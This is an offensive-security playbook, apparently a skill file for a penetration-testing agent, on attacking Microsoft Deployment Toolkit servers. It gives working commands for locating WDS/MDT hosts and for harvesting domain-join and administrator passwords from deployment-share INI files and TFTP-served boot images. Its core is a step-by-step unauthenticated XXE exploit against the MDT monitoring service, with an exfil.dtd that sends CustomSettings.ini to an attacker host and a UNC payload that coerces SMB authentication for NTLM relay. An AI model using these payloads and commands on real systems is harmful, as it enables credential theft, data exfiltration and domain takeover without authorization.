# MDT — Deployment Share Abuse

## MDT

MDT automates OS/application deployment from a central **deployment share** (Lite Touch PXE via
WDS, or bootable media). The domain-join account in `CustomSettings.ini` is routinely
over-delegated (Microsoft's `Set-OUPermissions.ps1` grants it full control of computer objects in
the OU) — treat it as tier-0 once recovered.

### Locating the MDT Server

A WDS server integrated with AD registers a `serviceConnectionPoint` on its computer object
(`CN=<HOST>-Remote-Installation-Services`, class `intellimirrorSCP`), readable by any authenticated
user; its `netboot*` attributes (`netbootAnswerRequests`, `netbootAnswerOnlyValidClients`) say whom
it answers — one that answers every client hands its boot image to anyone on its segment.

```bash
ldapsearch -LLL -H ldap://<DC_IP> -x -D '<USER>@<DOMAIN>' -w '<PASS>' -b "DC=DOMAIN,DC=LOCAL" \
  '(objectClass=intellimirrorSCP)' distinguishedName netbootServer netbootAnswerRequests netbootAnswerOnlyValidClients
nxc smb <HOST> -u <USER> -p <PASS> --shares      # a share remarked "MDT Deployment Share" (DeploymentShare$) confirms MDT
nmap -Pn -p 9800,9801 <HOST>                      # the monitoring service, when the admin enabled it
nmap -Pn -sU -p 69 <HOST>                         # TFTP: WDS serves boot images
```

A host MDT deployed says where it came from. The task sequence's Tattoo step leaves
`HKLM\SOFTWARE\Microsoft\Deployment 4` (deployment method, task sequence, timestamp), and
`C:\Windows\Panther\Unattend.xml` keeps the UNC path the image was installed from, its credentials removed:

```powershell
reg query "HKLM\SOFTWARE\Microsoft\Deployment 4"
findstr /i "\\\\" C:\Windows\Panther\Unattend.xml
```

### Deployment Share Credential Harvesting

`Bootstrap.ini` and `CustomSettings.ini` (`DeploymentShare\Control\`) are
plaintext-readable by anyone who can reach the share and routinely carry
domain-join and network-resource credentials:

| Key | Holds |
|---|---|
| `DomainAdmin` / `DomainAdminPassword` | domain-join account |
| `UserID` / `UserPassword` | network resource access |
| `AdminPassword` | local administrator |
| `ADDSUserName` / `ADDSPassword` | DC promotion during deployment |
| `Password` | member-server-to-DC promotion |
| `SafeModeAdminPassword` | DSRM password (DC deployments) |
| `TPMOwnerPassword` | TPM owner password |
| `DBID` / `DBPwd` | SQL Server connection |
| `OSDBitLockerRecoveryPassword` | BitLocker recovery |

```powershell
type \\<DeploymentServer>\DeploymentShare$\Control\Bootstrap.ini
type \\<DeploymentServer>\DeploymentShare$\Control\CustomSettings.ini
```

Further credentials are frequently left in per-task-sequence config and
supporting scripts — check all of these too:

```
DeploymentShare\Control\<TASKSEQUENCENAME>\ts.xml
DeploymentShare\Scripts\
DeploymentShare\Applications\
```

### Boot Image over TFTP

Boot media embeds a copy of `Bootstrap.ini` (`Deploy\Scripts\Bootstrap.ini` in the image) —
extractable without share access. WDS serves the Lite Touch image over TFTP (69/udp), no auth,
static name — no PXE exchange needed once the WDS server is known:

```bash
# curl speaks TFTP; %5C is the backslash WDS paths use. x86 hosts: \Boot\x86\Images\LiteTouchPE_x86.wim
curl -s -o LiteTouchPE_x64.wim 'tftp://<WDS_IP>/%5CBoot%5Cx64%5CImages%5CLiteTouchPE_x64.wim'
7z x LiteTouchPE_x64.wim -oExtracted          # also takes a LiteTouchPE_*.iso
find Extracted -iname bootstrap.ini -exec cat {} +
```

On the WDS server's own broadcast domain and with no credentials, `wtftp` (not in the image:
operator-provisioned) plays a PXE client: it reads the boot server from the DHCP offer, parses the BCD file for the
image path and downloads the image. It needs a raw socket on the interface of that segment; through a routed VPN
there is no broadcast to answer, so use the LDAP lookup above and the direct TFTP fetch.

```bash
wtftp wtftp -i <IFACE>                         # -t <WDS_IP> when the server is known
```

The share itself answering to the recovered account, or to the current one, is the next check
(§ Deployment Share Credential Harvesting).

### Monitoring Service: Unauthenticated XXE

MDT's optional monitoring service (`Microsoft.BDD.MonitorService.exe`) listens on **9800/tcp**
(events) and **9801/tcp** (OData data API), no authentication; `GetSettings` parses a record's
`Settings` with `XmlDocument.LoadXml`, external entities resolved. MDT was retired in January 2026
without a fix, so a reachable service stays exploitable. It yields, with no credential: a file read
on the MDT server as the service account, and an authentication of that account.

```bash
curl -s -o /dev/null -w '%{http_code}\n' 'http://<MDT>:9801/MDTMonitorData/Computers'    # 200: the service is on
```

Ports 9800/9801 answering `503 Service Unavailable` from `Microsoft-HTTPAPI/2.0`
mean the URL is registered with http.sys but the monitoring service is not
answering yet — it starts late after boot. That is not "closed": re-probe
`http://<MDT>:9801/MDTMonitorData/Computers` for a 200 before recording the
surface as dead.

Every step writes or reads one record the attack creates. The record shows in the Deployment Workbench's
Monitoring node under its computer name and the service purges it after three days: it is a change on the target
(`state-change` gate, `record_cleanup`; delete it with `curl -X DELETE` on the record's URL when done).

```bash
# 1. register a computer: the answer's text is the record's GUID
GUID=$(curl -s "http://<MDT>:9800/MDTMonitorEvent/PostEvent?uniqueID=&computerName=<NAME>&messageID=41000&severity=1&stepName=Test&currentStep=1&totalSteps=1&id=$(cat /proc/sys/kernel/random/uuid)&message=test&dartIP=&dartPort=&dartTicket=&vmHost=&vmName=" | sed 's/<[^>]*>//g')
# 2. its numeric id in the data API (<d:ID>)
ID=$(curl -s -G 'http://<MDT>:9801/MDTMonitorData/Computers' --data-urlencode "\$filter=UniqueID eq guid'$GUID'" | grep -o '<d:ID[^>]*>[0-9]*' | grep -o '[0-9]*$')
# 3. put the payload in its Settings field (204 on success); settings.json is {"Settings": "<the XML below>"}
curl -s -o /dev/null -w '%{http_code}\n' -X MERGE "http://<MDT>:9801/MDTMonitorData/Computers($ID)" -H 'Content-Type: application/json' --data-binary @settings.json
# 4. make the service parse it
curl -s "http://<MDT>:9800/MDTMonitorEvent/GetSettings?uniqueID=$GUID"
```

**File read (out of band).** The payload names a DTD served from a booked port (`listener_request("http")`,
`skill_ref('ad-methodology', 'relay-lateral-movement')` § Listener Ports); the DTD reads the file and sends it back in a request:

```
settings.json   {"Settings": "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY % dtd SYSTEM \"http://<ATTACKER_IP>:<HTTP_PORT>/exfil.dtd\">%dtd;]><Settings>test</Settings>"}

exfil.dtd       <!ENTITY % file SYSTEM "file:///C:/DeploymentShare/Control/CustomSettings.ini">
                <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER_IP>:<HTTP_PORT>/?data=%file;'>">
                %eval;
                %exfil;
```

Serve `exfil.dtd` with `python3 -m http.server <HTTP_PORT>` as a job before step 4: the server's log then holds
two requests from the MDT server, the DTD and `GET /?data=…` with the file percent-encoded
(`python3 -c 'import sys,urllib.parse; print(urllib.parse.unquote(sys.argv[1]))' '<data>'`). No second request
means the file path is wrong or the entity did not resolve; the DTD request alone proves the XXE.

The path is the share's folder on disk, not its UNC name (`C:\DeploymentShare` by default; also
`C:/DeploymentShare`, `D:/DeploymentShare`, or the folder named in `Bootstrap.ini`'s `DeployRoot`) —
the deployment share is often on a second volume, so work through the drive letters. The XXE's error
text is an existence oracle: the service's answer distinguishes a missing directory, a missing file and
an access-denied file, which locates `DeploymentShare\Control\` when the drive letter is unknown. The
read runs as the monitoring service account, whose access differs from the SMB identities held.
`Control/Bootstrap.ini` proves the read with a small file; `Control/CustomSettings.ini` carries the
domain-join account (table above). `wtftp exfil ...` sends the same requests but listens on unbooked
ports 8000/9000 — use the steps above.

With a UNC path as the entity the server opens it over SMB as the service's account (machine
account under Local System, or the domain service account it was given). The first auth the
receiver logs names it (`DOMAIN\HOST$` or `DOMAIN\<service account>`) — capture one before planning
a relay.

```
settings.json   {"Settings": "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"\\\\<ATTACKER_IP>\\share\">]><Settings>&xxe;</Settings>"}
```

SMB arrives on 445: book 445 where the victim reaches the pod directly, else its receiver sits behind
a pivot (`skill_ref('ad-methodology', 'relay-lateral-movement')` § Listener Ports), and what a relayed machine account is worth is
`skill_ref('ad-methodology', 'relay-ntlm')` § NTLM relay (ADCS HTTP enrollment, LDAP for RBCD or shadow
credentials on the server's own account). `wtftp coerce -t <MDT> -d <ATTACKER_IP>` sends the same four
requests.
